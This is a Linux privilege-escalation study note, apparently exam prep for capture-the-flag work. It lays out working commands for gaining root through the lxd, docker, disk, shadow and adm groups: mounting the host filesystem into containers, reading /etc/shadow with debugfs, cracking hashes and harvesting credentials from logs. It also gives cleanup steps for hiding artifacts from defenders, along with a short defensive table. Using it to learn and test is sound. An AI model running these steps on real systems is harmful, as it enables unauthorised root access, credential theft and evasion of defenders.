# Privileged Groups — Privilege Escalation
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ LINPE_HUB]]

> [!TLDR]
> **WHEN:** The current user is a member of a high-risk Linux group (e.g., `lxd`, `docker`, `disk`, `adm`, `shadow`).
>
> **FLOW:** ENUMERATE GROUPS → IDENTIFY HIGH-RISK MEMBERSHIP → EXECUTE GROUP-SPECIFIC ESCALATION → VERIFY → CLEANUP
>
> **PRIMARY CHECKS:** `id` → `groups` → `getent group`
>
> **GOAL:** Leverage group-level permissions (container management, raw disk access, or administrative file access) to escalate to `root` or extract sensitive credentials.

---

## 🎯 OBJECTIVE

Exploit membership in privileged Linux groups to gain unauthorized access to host resources, container root, or sensitive files. Misconfigured group assignments often bypass traditional file permission checks, providing direct paths to full system compromise without requiring kernel exploits or SUID abuse.

---

# 🔎 01 — DISCOVERY

## Automated

```bash
# Check current user's group memberships
id
groups

# Automated privileged group detection
for group in lxd docker disk adm shadow staff video audio; do
    if id | grep -q "$group"; then
        echo "[!] PRIVILEGED GROUP FOUND: $group"
    fi
done
```

## Manual

### System-Wide Group Analysis

```bash
# View all groups and their members
cat /etc/group

# Query specific high-risk groups
getent group lxd
getent group docker
getent group disk
getent group adm
getent group shadow
```

### Resource Availability Check

```bash
# For LXD/Docker: Check for existing images/containers
lxc image list
lxc list
docker images
docker ps -a

# For Disk: Identify block devices
lsblk
fdisk -l 2>/dev/null

# For ADM/Shadow: Check log readability
find /var/log -type f -readable 2>/dev/null | head -10
```

> [!CHECK]  
> **High-Risk Group Impacts:**
> - **`lxd` / `lxc`**: Container root is equivalent to host root. Can mount host filesystem.
> - **`docker`**: Can mount the host root filesystem (`/`) into a container.
> - **`disk`**: Raw block device access. Can read/modify any file on the disk, bypassing filesystem permissions.
> - **`adm`**: Read access to all system logs (potential credential harvesting).
> - **`shadow`**: Direct read access to `/etc/shadow` (password hash extraction).
> - **`staff`**: Write access to `/usr/local` (potential binary hijacking).

---

# 🧭 02 — DECISION TREE

```text
                     USER GROUPS ENUMERATED
                          │
                          ▼
                 Is user in a high-risk group?
                    │           │
                   YES          NO
                    │           │
                    ▼           ▼
              Which group?      Move to other 
                    │           vectors (SUID, 
        ┌───────────┼───────────┐ Cron, etc.)
        ▼           ▼           ▼
      LXD         Docker       Disk / ADM / Shadow
        │           │           │
        ▼           ▼           ▼
    Mount host    Mount host   debugfs / Read 
    filesystem    filesystem   /var/log or /etc/shadow
    via LXC       via Docker   
        │           │           │
        └─────┬─────┴─────┬─────┘
              ▼           ▼
        Extract root flag / 
        Spawn root shell /
        Crack hashes
              │
              ▼
            ROOT
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — LXD Group (Container Root = Host Root)

> [!WHEN]  
> User is in the `lxd` group. LXD runs containers with elevated privileges, allowing the host filesystem to be mounted and modified.

### CHECK

```bash
id | grep lxd
lxc image list  # Verify an image is available (e.g., alpine, ubuntu)
```

### EXPLOIT

```bash
# 1. Initialize LXD (if not already done, accept defaults)
lxd init --minimal

# 2. Create a privileged container and mount the host root filesystem
lxc init alpine pwn -c security.privileged=true
lxc config device add pwn host-root disk source=/ path=/mnt/root recursive=true

# 3. Start and enter the container
lxc start pwn
lxc exec pwn /bin/sh
```

### VERIFY

```bash
# Inside the container, you are root. The host filesystem is at /mnt/root
id
ls -la /mnt/root/root/
cat /mnt/root/root/root.txt
```

---

## Attack Vector 2 — Docker Group (Host Filesystem Mount)

> [!WHEN]  
> User is in the `docker` group. Docker daemon runs as root, and group members can spawn containers with arbitrary volume mounts.

### CHECK

```bash
id | grep docker
docker images  # Check for available images (e.g., ubuntu, alpine)
```

### EXPLOIT

```bash
# 1. Run a container, mounting the host root filesystem to /hostfs
docker run -v /:/hostfs -it ubuntu bash

# 2. (Optional) Chroot into the host filesystem for a cleaner environment
chroot /hostfs bash
```

### VERIFY

```bash
# Inside the container/chroot
id
cat /hostfs/etc/shadow
# OR if chrooted:
cat /etc/shadow
```

---

## Attack Vector 3 — Disk Group (Raw Device Access)

> [!WHEN]  
> User is in the `disk` group. This grants read/write access to raw block devices (e.g., `/dev/sda1`), bypassing all filesystem-level permissions.

### CHECK

```bash
id | grep disk
lsblk  # Identify the primary partition (e.g., /dev/sda1, /dev/vda1)
```

### EXPLOIT

```bash
# 1. Use debugfs to interact with the ext2/ext3/ext4 filesystem
debugfs /dev/sda1

# 2. Inside debugfs, read sensitive files directly from the disk
debugfs: cat /etc/shadow
debugfs: cat /root/root.txt

# 3. (Advanced) Modify files or dump the entire filesystem
debugfs: dump /etc/shadow /tmp/shadow_dump
```

---

## Attack Vector 4 — ADM / Shadow Groups (Credential Harvesting)

> [!WHEN]  
> User is in the `adm` (log access) or `shadow` (password hash access) group.

### CHECK

```bash
id | grep -E "adm|shadow"
```

### EXPLOIT — Shadow Group

```bash
# Directly read the password hash file
cat /etc/shadow

# Extract root hash and crack locally
grep '^root:' /etc/shadow > hash.txt
john --wordlist=/usr/share/wordlists/rockyou.txt hash.txt
```

### EXPLOIT — ADM Group

```bash
# Search all readable logs for plaintext credentials, API keys, or sudo commands
grep -r -i -E "password=|passwd=|api_key=|sudo" /var/log/ 2>/dev/null

# Check auth logs for successful sudo usage or SSH logins
cat /var/log/auth.log | grep -i "accepted\|sudo"
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```bash
# For container escapes
id
cat /etc/hostname  # Should show the host's hostname, not the container's
cat /mnt/root/etc/hostname

# For hash cracking
john --show hash.txt
```

> [!SUCCESS]  
> Expected elevated context:
> 
> `uid=0(root) gid=0(root) groups=0(root)` (or possession of root credentials).

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> Remove created containers, images, and dumped files to maintain operational security and system stability.

### LXD Cleanup

```bash
# Stop and delete the malicious container
lxc stop pwn
lxc delete pwn

# (Optional) Remove the imported image if no longer needed
lxc image delete alpine
```

### Docker Cleanup

```bash
# Find and remove the malicious container
docker ps -a
docker rm -f <container_id>

# Remove the downloaded image if it wasn't there before
docker rmi ubuntu
```

### File Cleanup

```bash
# Remove dumped files
rm -f /tmp/shadow_dump /tmp/hash.txt
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
PRIVILEGED GROUPS
│
├── User in `lxd` group?
│      └── YES → lxc init (privileged=true) → mount / to /mnt/root → lxc exec
│
├── User in `docker` group?
│      └── YES → docker run -v /:/hostfs -it ubuntu bash → chroot /hostfs
│
├── User in `disk` group?
│      └── YES → debugfs /dev/sda1 → cat /etc/shadow
│
├── User in `shadow` group?
│      └── YES → cat /etc/shadow → Crack hashes locally
│
└── User in `adm` group?
       └── YES → grep -r "password" /var/log/ → Harvest credentials
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check user groups|`id` / `groups`|
|Check specific group members|`getent group <group>`|
|LXD: Create privileged container|`lxc init alpine pwn -c security.privileged=true`|
|LXD: Mount host filesystem|`lxc config device add pwn host-root disk source=/ path=/mnt/root recursive=true`|
|LXD: Execute container|`lxc start pwn && lxc exec pwn /bin/sh`|
|Docker: Mount host root|`docker run -v /:/hostfs -it ubuntu bash`|
|Disk: Access raw filesystem|`debugfs /dev/sda1` → `cat /etc/shadow`|
|Shadow: Extract root hash|`grep '^root:' /etc/shadow`|
|ADM: Search logs for creds|`grep -r -i "password" /var/log/ 2>/dev/null`|
|Cleanup LXD|`lxc stop pwn && lxc delete pwn`|
|Cleanup Docker|`docker rm -f <container_id>`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|LXD/Docker Escape|Audit logs showing `lxc` or `docker` execution by non-root users|Remove users from `lxd`/`docker` groups; use rootless containers or strict AppArmor/SELinux profiles|
|Disk Group Abuse|Unusual execution of `debugfs`, `dd`, or direct `/dev/` access|Restrict `disk` group membership strictly to system services; monitor block device access|
|Log/Shadow Reading|File access alerts on `/etc/shadow` or `/var/log/auth.log`|Use `adm` only for specific log-forwarding services, not interactive users; enforce strong password policies|
|Container Persistence|Unexpected containers or images in `docker ps -a` / `lxc list`|Regularly audit container registries and running instances; implement image signing|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **The vulnerability is not "the group exists."**
> 
> The vulnerability is **the assignment of a user to a group that inherently bypasses standard discretionary access controls (DAC), granting them the ability to manipulate host resources, read sensitive files, or spawn privileged execution contexts.**

> [!TLDR]  
> **1. Run `id` → 2. Identify high-risk groups (`lxd`, `docker`, `disk`, `adm`, `shadow`) → 3. Execute group-specific escalation (mount, debugfs, or grep) → 4. Verify root/creds → 5. Clean up containers/artifacts.**

> [!WARNING]  
> **Docker and LXD escalations are effectively root equivalents.** If you are in these groups, you already have the power to modify any file on the host system. Treat these vectors with the same priority as a direct root shell. Always clean up spawned containers to avoid leaving obvious artifacts for defenders.

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ LINPE_HUB]]  ·  Manual home → [[README]]

